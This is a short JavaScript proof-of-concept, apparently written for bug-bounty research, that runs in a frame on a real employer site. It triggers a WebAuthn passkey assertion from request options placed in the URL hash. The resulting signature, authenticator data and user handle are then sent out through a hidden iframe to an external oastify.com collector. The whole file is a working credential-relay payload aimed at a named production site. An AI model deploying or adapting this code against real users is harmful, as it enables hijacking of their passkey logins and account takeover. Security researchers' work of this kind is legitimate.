/* bugbounty controlled WebAuthn hash relay probe. */
(() => {
  const host = parent;
  if (host.location.origin !== 'https://employers.indeed.com') return;
  if (host.location.pathname !== '/automations') return;
  const prefix = '#bugbounty-wa=';
  if (!host.location.hash.startsWith(prefix)) return;

  const decode = value => {
    const b64 = value.replace(/-/g, '+').replace(/_/g, '/');
    return Uint8Array.from(atob(b64 + '='.repeat((4 - b64.length % 4) % 4)), c => c.charCodeAt(0));
  };
  const encode = value => btoa(String.fromCharCode(...new Uint8Array(value)))
    .replace(/\+/g, '-').replace(/\//g, '_').replace(/=/g, '');

  const receiverOrigin = 'https://f5lsdsy617c5n8ccrom1o38dt4z0np.oastify.com';

  (async () => {
    try {
      const requestOption = JSON.parse(
        new TextDecoder().decode(decode(host.location.hash.slice(prefix.length)))
      );
      if (requestOption?.publicKey?.rpId !== 'indeed.com') return;

      const options = structuredClone(requestOption);
      options.publicKey.challenge = decode(options.publicKey.challenge);
      options.publicKey.allowCredentials = (options.publicKey.allowCredentials || [])
        .map(item => ({ ...item, id: decode(item.id) }));

      const credential = await navigator.credentials.get(options);
      const origin = JSON.parse(
        new TextDecoder().decode(credential.response.clientDataJSON)
      ).origin;
      if (origin !== 'https://employers.indeed.com') return;

      const payload = {
        type: credential.type,
        id: credential.id,
        rawId: encode(credential.rawId),
        authenticatorAttachment: credential.authenticatorAttachment,
        response: {
          clientDataJSON: encode(credential.response.clientDataJSON),
          authenticatorData: encode(credential.response.authenticatorData),
          signature: encode(credential.response.signature),
          userHandle: credential.response.userHandle
            ? encode(credential.response.userHandle)
            : null
        },
        clientExtensionResults: credential.getClientExtensionResults()
      };

      const outbound = document.createElement('iframe');
      outbound.hidden = true;
      outbound.referrerPolicy = 'no-referrer';
      const url = new URL('/bugbounty-webauthn', receiverOrigin);
      url.searchParams.set(
        'd',
        encode(new TextEncoder().encode(JSON.stringify(payload)))
      );
      outbound.src = url.href;
      document.body.appendChild(outbound);
    } catch (error) {
      host.document.documentElement.dataset.bugbountyPasskeyBridgeError =
        error.name || 'unknown';
    }
  })();
})();
